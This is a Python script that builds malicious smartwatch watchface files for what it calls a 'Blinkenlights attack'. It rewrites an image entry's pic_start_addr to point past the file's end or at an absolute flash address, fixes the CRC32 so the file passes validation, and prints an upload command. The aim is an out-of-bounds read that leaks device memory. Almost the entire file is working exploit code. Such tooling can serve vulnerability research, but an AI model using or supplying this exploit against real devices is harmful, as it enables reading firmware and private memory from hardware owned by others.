import struct
import zlib
import os
import sys

HEADER_SIZE = 24
ENTRY_SIZE = 24

def craft_oob(input_bin, output_bin, entry_idx=0, target_offset=None, delta=0x10000):
    with open(input_bin, 'rb') as f:
        data = bytearray(f.read())

    file_size = len(data)
    print(f"Input: {input_bin} ({file_size} bytes)")

    entry_count = 0
    while entry_count < len(data) // ENTRY_SIZE:
        offset = entry_count * ENTRY_SIZE
        type_val = struct.unpack_from('<H', data, offset)[0]
        if type_val == 0 and entry_count > 1:
            break
        entry_count += 1

    real_entries = entry_count - 1  # exclude header entry (index 0)
    print(f"Entries: {real_entries}")

    if entry_idx >= real_entries:
        print(f"Error: entry_idx {entry_idx} >= {real_entries}")
        sys.exit(1)

    entry_offset = (entry_idx + 1) * ENTRY_SIZE
    orig_type = struct.unpack_from('<H', data, entry_offset)[0]
    orig_w = struct.unpack_from('<H', data, entry_offset + 2)[0]
    orig_offset = struct.unpack_from('<I', data, entry_offset + 4)[0]
    orig_h = struct.unpack_from('<H', data, entry_offset + 8)[0]
    orig_x = struct.unpack_from('<H', data, entry_offset + 10)[0]
    orig_y = struct.unpack_from('<H', data, entry_offset + 12)[0]

    frame_size = orig_w * orig_h * 2
    safe_max = file_size - frame_size

    if target_offset is not None:
        new_offset = target_offset
    else:
        new_offset = file_size + delta

    print(f"\nEntry [{entry_idx}] type=0x{orig_type:04X} {orig_w}x{orig_h}")
    print(f"  Original pic_start_addr: 0x{orig_offset:08X}")
    print(f"  Frame size: {frame_size} bytes ({frame_size/1024:.1f}KB)")
    print(f"  Safe max offset: 0x{safe_max:08X}")
    print(f"  NEW pic_start_addr: 0x{new_offset:08X}")
    oob_bytes = new_offset - safe_max
    if oob_bytes > 0:
        print(f"  OOB READ: {oob_bytes} bytes ({oob_bytes/1024:.1f}KB) past buffer!")

    struct.pack_into('<I', data, entry_offset + 4, new_offset)

    crc_val = zlib.crc32(bytes(data[HEADER_SIZE:])) & 0xFFFFFFFF
    struct.pack_into('<I', data, 8, crc_val)
    print(f"  CRC32: 0x{crc_val:08X}")

    with open(output_bin, 'wb') as f:
        f.write(data)

    print(f"\nOutput: {output_bin} ({len(data)} bytes)")
    print("Upload with: python tools/watchface_studio.py upload <bin>")

def craft_oob_flash(input_bin, output_bin, flash_addr=0x12000000, entry_idx=0):
    """Set pic_start_addr to an absolute flash address (like Byterialab)."""
    with open(input_bin, 'rb') as f:
        data = bytearray(f.read())

    file_size = len(data)
    entry_offset = (entry_idx + 1) * ENTRY_SIZE
    orig_type = struct.unpack_from('<H', data, entry_offset)[0]
    orig_w = struct.unpack_from('<H', data, entry_offset + 2)[0]
    orig_h = struct.unpack_from('<H', data, entry_offset + 8)[0]

    frame_size = orig_w * orig_h * 2
    print(f"\nEntry [{entry_idx}] type=0x{orig_type:04X} {orig_w}x{orig_h}")
    print(f"  Setting pic_start_addr to flash address: 0x{flash_addr:08X}")
    print(f"  Frame size: {frame_size} bytes")

    struct.pack_into('<I', data, entry_offset + 4, flash_addr)

    crc_val = zlib.crc32(bytes(data[HEADER_SIZE:])) & 0xFFFFFFFF
    struct.pack_into('<I', data, 8, crc_val)
    print(f"  CRC32: 0x{crc_val:08X}")

    with open(output_bin, 'wb') as f:
        f.write(data)
    print(f"Output: {output_bin}")

def list_entries(input_bin):
    with open(input_bin, 'rb') as f:
        data = f.read()

    entry_count = 0
    while entry_count * ENTRY_SIZE < len(data):
        offset = entry_count * ENTRY_SIZE
        type_val = struct.unpack_from('<H', data, offset)[0]
        if type_val == 0 and entry_count > 1:
            break
        entry_count += 1

    print(f"\nEntries in {input_bin}:")
    print(f"  {'#':<4} {'Type':<8} {'Size':<14} {'Addr':<12} {'Pos':<12} {'Frames':<6}")
    print(f"  {'-'*56}")
    for i in range(1, entry_count):
        offset = i * ENTRY_SIZE
        type_val = struct.unpack_from('<H', data, offset)[0]
        w = struct.unpack_from('<H', data, offset + 2)[0]
        addr = struct.unpack_from('<I', data, offset + 4)[0]
        h = struct.unpack_from('<H', data, offset + 8)[0]
        x = struct.unpack_from('<H', data, offset + 10)[0]
        y = struct.unpack_from('<H', data, offset + 12)[0]
        anim_cnt = data[offset + 16]
        fs = w * h * 2 * max(anim_cnt, 1)
        safe = addr + fs <= len(data)
        marker = "OK" if safe else "OOB!"
        print(f"  [{i-1:<2}] 0x{type_val:04X} {w}x{h:<6} 0x{addr:08X} ({x},{y:<4}) {anim_cnt:<3}  {marker}")

if __name__ == '__main__':
    import argparse
    parser = argparse.ArgumentParser(description="Craft OOB watchface for Blinkenlights attack")
    parser.add_argument("input", help="Input .bin watchface")
    parser.add_argument("output", nargs="?", help="Output .bin (default: input_oob.bin)")
    parser.add_argument("--entry", type=int, default=0, help="Entry index to modify (default: 0 = first)")
    parser.add_argument("--offset", type=lambda x: int(x, 0), default=None, help="Target pic_start_addr (hex or dec)")
    parser.add_argument("--delta", type=lambda x: int(x, 0), default=0x10000, help="Bytes past file end (default: 0x10000)")
    parser.add_argument("--flash", type=lambda x: int(x, 0), default=None, help="Absolute flash address (e.g. 0x12000000)")
    parser.add_argument("--list", action="store_true", help="List entries and exit")

    args = parser.parse_args()

    if args.list:
        list_entries(args.input)
        sys.exit(0)

    out = args.output or args.input.replace('.bin', '_oob.bin')
    if args.flash is not None:
        craft_oob_flash(args.input, out, flash_addr=args.flash, entry_idx=args.entry)
    else:
        craft_oob(args.input, out, entry_idx=args.entry, target_offset=args.offset, delta=args.delta)
